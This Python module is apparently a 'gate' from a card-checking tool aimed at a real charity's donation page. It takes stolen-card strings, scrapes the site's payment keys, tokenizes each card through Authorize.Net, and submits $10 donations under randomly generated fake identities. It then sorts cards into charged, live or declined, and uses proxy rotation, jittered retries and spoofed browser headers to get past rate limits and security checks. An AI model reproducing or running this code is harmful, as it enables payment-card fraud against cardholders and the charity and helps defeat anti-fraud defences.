"""authnet_gate.py — Authorize.Net (helpingisraelfund.com) — GiveWP flow.

MONTANA-compatible: returns {status, message, result_type, card_info, proxy_ip}.
"""
from __future__ import annotations

import base64
import json
import random
import re
import string
import uuid

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from gates.luma import (
        get_cached_bin_info, format_proxy_for_requests,
        get_proxy_display_name, get_available_proxy, release_proxy,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def get_available_proxy(ip_only=False): return None
    def release_proxy(p): pass

SITE = "https://helpingisraelfund.com"
DONATE_URL = f"{SITE}/donate/"
FORM_ID = "306"
AUTH_URL = "https://api2.authorize.net/xml/v1/request.api"
TIMEOUT = 25

# ── Billing data pools ─────────────────────────────────────────
_FIRST = ["James", "John", "Robert", "Michael", "William", "David", "Richard", "Joseph", "Thomas", "Charles"]
_LAST  = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez"]
_CITIES = [("New York", "NY", "10001"), ("Los Angeles", "CA", "90001"),
           ("Chicago", "IL", "60601"), ("Houston", "TX", "77001"),
           ("Phoenix", "AZ", "85001"), ("Dallas", "TX", "75201"),
           ("San Diego", "CA", "92101"), ("San Jose", "CA", "95101")]
_STREETS = ["Main", "Oak", "Pine", "Maple", "Cedar", "Elm", "Washington", "Lake", "Hill", "Park"]


def _rand_billing():
    fn = random.choice(_FIRST)
    ln = random.choice(_LAST)
    email = f"{fn.lower()}{ln.lower()}{random.randint(100, 999)}@gmail.com"
    city, state, zp = random.choice(_CITIES)
    street = f"{random.randint(100, 9999)} {random.choice(_STREETS)} St"
    return {
        "first": fn, "last": ln, "email": email,
        "city": city, "state": state, "zip": zp, "street": street,
    }


def _ua():
    return ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36")


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown"),
        }
    except Exception:
        return {}


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


# ── Response classification ────────────────────────────────────
_CHARGED_KW = (
    "thank you for your donation", "donation confirmation", "donation confirmed",
    "give-donation-confirmation", "give-success", "was successful",
    "transaction was approved", "your donation was successful",
    "payment receipt", "receipt number",
)
_APPROVED_KW = (
    "insufficient funds", "incorrect cvc", "invalid cvc", "incorrect cvv",
    "invalid cvv", "security code is incorrect", "security code is invalid",
    "incorrect zip", "zip mismatch", "cvv mismatch",
    "3d secure", "requires_action", "otp required",
)
_DECLINED_KW = (
    "card was declined", "your card was declined", "was declined",
    "card declined", "transaction was declined", "donation failed",
    "payment failed", "do not honor", "do_not_honor",
    "expired card", "card has expired", "card_declined",
    "pickup_card", "lost_card", "stolen_card", "suspected fraud",
    "call_issuer", "transaction not allowed", "invalid card number",
    "incorrect number", "processing error", "generic_error",
    "duplicate transaction",
)

def _strip_html(html: str) -> str:
    """Remove script, style, comments — leaving only visible text."""
    s = re.sub(r"<script[^>]*>.*?</script>", " ", html, flags=re.DOTALL | re.IGNORECASE)
    s = re.sub(r"<style[^>]*>.*?</style>", " ", s, flags=re.DOTALL | re.IGNORECASE)
    s = re.sub(r"<!--.*?-->", " ", s, flags=re.DOTALL)
    s = re.sub(r"<[^>]+>", " ", s)
    s = re.sub(r"\s+", " ", s).strip()
    return s


def _clean(msg, limit=100):
    s = _strip_html(str(msg or ""))
    # إزالة كل حاجة بعد أول جملة مفيدة
    for stop in (". ", "! ", "? "):
        idx = s.find(stop)
        if 0 < idx < 80:
            return s[:idx + 1]
    return s[:limit] if s else "Unknown"


def _classify(text):
    # strip HTML first (in case raw page passed in)
    clean_text = _strip_html(str(text or ""))
    low = clean_text.lower()
    if not low.strip():
        return "declined", "Empty response"
    for kw in _CHARGED_KW:
        if kw in low:
            if any(d in low for d in ("declined", "do_not_honor", "expired", "error", "failed")):
                break
            return "charged", _clean(text)
    for kw in _APPROVED_KW:
        if kw in low:
            return "approved", _clean(text)
    for kw in _DECLINED_KW:
        if kw in low:
            return "declined", _clean(text)
    return "declined", _clean(text)


# ── Core flow ──────────────────────────────────────────────────
def authnet_charge(ccx, proxy_str=None):
    """Authorize.Net (helpingisraelfund.com) — MONTANA-compatible."""
    using_default = False
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default = bool(proxy_str)

    proxy_display = "Direct"
    if proxy_str:
        try: proxy_display = get_proxy_display_name(proxy_str)
        except Exception: proxy_display = proxy_str

    try:
        parts = re.sub(r"[^0-9|]+", "", ccx).split("|")
        if len(parts) < 4:
            return _ret("declined", "INVALID_FORMAT", "ERROR", {}, proxy_display)

        cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
        if len(yy) == 2:
            yy = "20" + yy
        elif len(yy) == 4:
            pass
        else:
            return _ret("declined", "Invalid year", "ERROR", {}, proxy_display)

        card_info = _bin_info(cc)
        ua = _ua()
        billing = _rand_billing()

        session = requests.Session()
        session.verify = False
        session.trust_env = False
        if proxy_str:
            try:
                p = format_proxy_for_requests(proxy_str)
                if p: session.proxies.update(p)
            except Exception: pass

        # ── Step 1: fetch donate page ──
        h1 = {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer": DONATE_URL,
        }
        try:
            r1 = session.get(DONATE_URL, params={"form-id": FORM_ID, "payment-mode": "authorize"},
                             headers=h1, timeout=TIMEOUT)
        except Exception as e:
            return _ret("error", f"init: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        if r1.status_code != 200:
            return _ret("error", f"HTTP {r1.status_code}", "ERROR", card_info, proxy_display)

        html = r1.text

        m1 = re.search(r'name="give-form-id-prefix"\s+value="([^"]+)"', html)
        m2 = re.search(r'name="give-form-id"\s+value="([^"]+)"', html)
        m3 = re.search(r'name="give-form-hash"\s+value="([^"]+)"', html)
        mk = re.search(r'clientKey\s*=\s*"([^"]+)"', html)
        ma = re.search(r'apiLoginID\s*=\s*"([^"]+)"', html)

        if not all([m1, m2, m3, mk, ma]):
            missing = [n for n, m in [("id_prefix", m1), ("form_id", m2), ("hash", m3), ("clientKey", mk), ("apiLoginID", ma)] if not m]
            return _ret("error", f"Extract failed: missing {missing}", "ERROR", card_info, proxy_display)

        id_prefix = m1.group(1)
        form_id = m2.group(1)
        nonce = m3.group(1)
        client_key = mk.group(1)
        api_login = ma.group(1)

        # ── Step 2: tokenize card at Authorize.Net ──
        tok_id = str(uuid.uuid4())
        tokenize_payload = {
            "securePaymentContainerRequest": {
                "merchantAuthentication": {"name": api_login, "clientKey": client_key},
                "data": {
                    "type": "TOKEN",
                    "id": tok_id,
                    "token": {
                        "cardNumber": cc,
                        "expirationDate": f"{mm}{yy[-2:]}",
                        "cardCode": cvv,
                    },
                },
            }
        }
        h2 = {
            "User-Agent": ua,
            "Accept": "*/*",
            "Content-Type": "application/json; charset=UTF-8",
            "Origin": SITE,
            "Referer": f"{SITE}/",
        }
        try:
            r2 = session.post(AUTH_URL, headers=h2, json=tokenize_payload, timeout=TIMEOUT)
        except Exception as e:
            return _ret("error", f"tokenize: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        try:
            tok_json = json.loads(r2.text.lstrip("\ufeff"))
        except Exception:
            tok_json = {}

        opaque = tok_json.get("opaqueData") or {}
        data_descriptor = opaque.get("dataDescriptor")
        data_value = opaque.get("dataValue")

        if not (data_descriptor and data_value):
            err_text = json.dumps(tok_json, default=str)[:250] if tok_json else (r2.text or "")[:250]
            st, msg = _classify(err_text)
            if st == "charged":
                return _ret("approved", "Card verified (no charge)", "CVV", card_info, proxy_display)
            if st == "approved":
                return _ret("approved", msg, "CVV", card_info, proxy_display)
            return _ret("declined", msg or "Tokenize failed", "DECLINED", card_info, proxy_display)

        # ── Step 3: submit donation form ──
        form_data = {
            "give-honeypot": "",
            "give-form-id-prefix": id_prefix,
            "give-form-id": form_id,
            "give-form-title": "Donation Form",
            "give-current-url": DONATE_URL,
            "give-form-url": DONATE_URL,
            "give-form-minimum": "10.00",
            "give-form-maximum": "999999.99",
            "give-form-hash": nonce,
            "give-recurring-logged-in-only": "",
            "give-logged-in-only": "1",
            "_give_is_donation_recurring": "0",
            "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
            "give-amount": "10.00",
            "payment-mode": "authorize",
            "give_first": billing["first"],
            "give_last": billing["last"],
            "give_company_option": "no",
            "give_company_name": "",
            "give_email": billing["email"],
            "give_comment": "",
            "card_number": "0000000000000000",
            "card_cvc": "000",
            "card_name": f"{billing['first']} {billing['last']}",
            "card_exp_month": "00",
            "card_exp_year": "00",
            "card_expiry": "00 / 00",
            "billing_country": "US",
            "card_address": billing["street"],
            "card_address_2": "",
            "card_city": billing["city"],
            "card_state": billing["state"],
            "card_zip": billing["zip"],
            "give_authorize_data_descriptor": data_descriptor,
            "give_authorize_data_value": data_value,
            "give_action": "purchase",
            "give-gateway": "authorize",
        }

        h3 = {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Cache-Control": "max-age=0",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": SITE,
            "Referer": DONATE_URL,
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-User": "?1",
            "sec-ch-ua": '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
        }
        # ── Step 3: submit with retry + jitter (server can reset on rapid-fire) ──
        import time as _time

        html3 = ""
        last_err = None
        for attempt in range(3):
            _time.sleep(random.uniform(0.8, 1.8))
            try:
                r3 = session.post(
                    DONATE_URL,
                    params={"payment-mode": "authorize", "form-id": FORM_ID},
                    headers=h3,
                    data=form_data,
                    timeout=(10, 45),
                    allow_redirects=True,
                )
                html3 = r3.text or ""
                last_err = None
                break
            except (requests.exceptions.ConnectionError, ConnectionResetError) as e:
                last_err = str(e)[:80]
                # try with a fresh session on next attempt
                try:
                    session.close()
                except Exception:
                    pass
                session = requests.Session()
                session.verify = False
                session.trust_env = False
                if proxy_str:
                    try:
                        p = format_proxy_for_requests(proxy_str)
                        if p: session.proxies.update(p)
                    except Exception:
                        pass
                _time.sleep(random.uniform(1.5, 3.0))
                continue
            except Exception as e:
                last_err = str(e)[:80]
                break

        if last_err and not html3:
            return _ret("error", f"submit: {last_err}", "ERROR", card_info, proxy_display)

        # Cloudflare / security check detection
        low3 = html3.lower()
        if "security check failed" in low3 or "just a moment" in low3 or "cf-chl" in low3:
            return _ret("error", "Site security block", "RATE_LIMIT", card_info, proxy_display)

        st, msg = _classify(html3)

        if st == "charged":
            # Extract just "Donation Confirmation" or similar
            if "donation confirmation" in msg.lower():
                short_msg = "Donation Confirmation - $10 CHARGE 🔥"
            elif "thank you" in msg.lower():
                short_msg = "Thank You - Donation Approved 🔥"
            else:
                short_msg = msg[:80]
            return _ret("approved", short_msg, "CHARGE", card_info, proxy_display)
        if st == "approved":
            return _ret("approved", msg, "CVV", card_info, proxy_display)
        if st == "declined":
            return _ret("declined", msg or "Declined", "DECLINED", card_info, proxy_display)
        return _ret("declined", msg or "Unknown", "DECLINED", card_info, proxy_display)

    except requests.Timeout:
        return _ret("error", "timeout", "ERROR", {}, proxy_display)
    except requests.RequestException as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    except Exception as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    finally:
        if using_default and proxy_str:
            try: release_proxy(proxy_str)
            except Exception: pass


def authnet_with_retry(ccx, proxy_str=None, max_attempts=3):
    """Same retry wrapper as braintree_1usd_with_retry."""
    if proxy_str == "":
        return authnet_charge(ccx, "")
    if proxy_str:
        return authnet_charge(ccx, proxy_str)

    # Direct first
    direct = authnet_charge(ccx, "")
    if direct.get("result_type") not in ("RATE_LIMIT", "ERROR"):
        return direct

    if direct.get("result_type") == "RATE_LIMIT":
        pass  # try proxies
    else:
        return direct  # real error, don't waste proxies

    tried = set()
    last = None
    for _ in range(max_attempts):
        p = get_available_proxy(ip_only=True)
        if not p or p in tried:
            break
        tried.add(p)
        r = authnet_charge(ccx, p)
        try: release_proxy(p)
        except Exception: pass
        last = r
        if r.get("result_type") not in ("RATE_LIMIT", "ERROR"):
            return r
    return last or direct


if __name__ == "__main__":
    import sys
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px = sys.argv[2] if len(sys.argv) > 2 else None
    import logging
    logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
    print(authnet_charge(raw, px))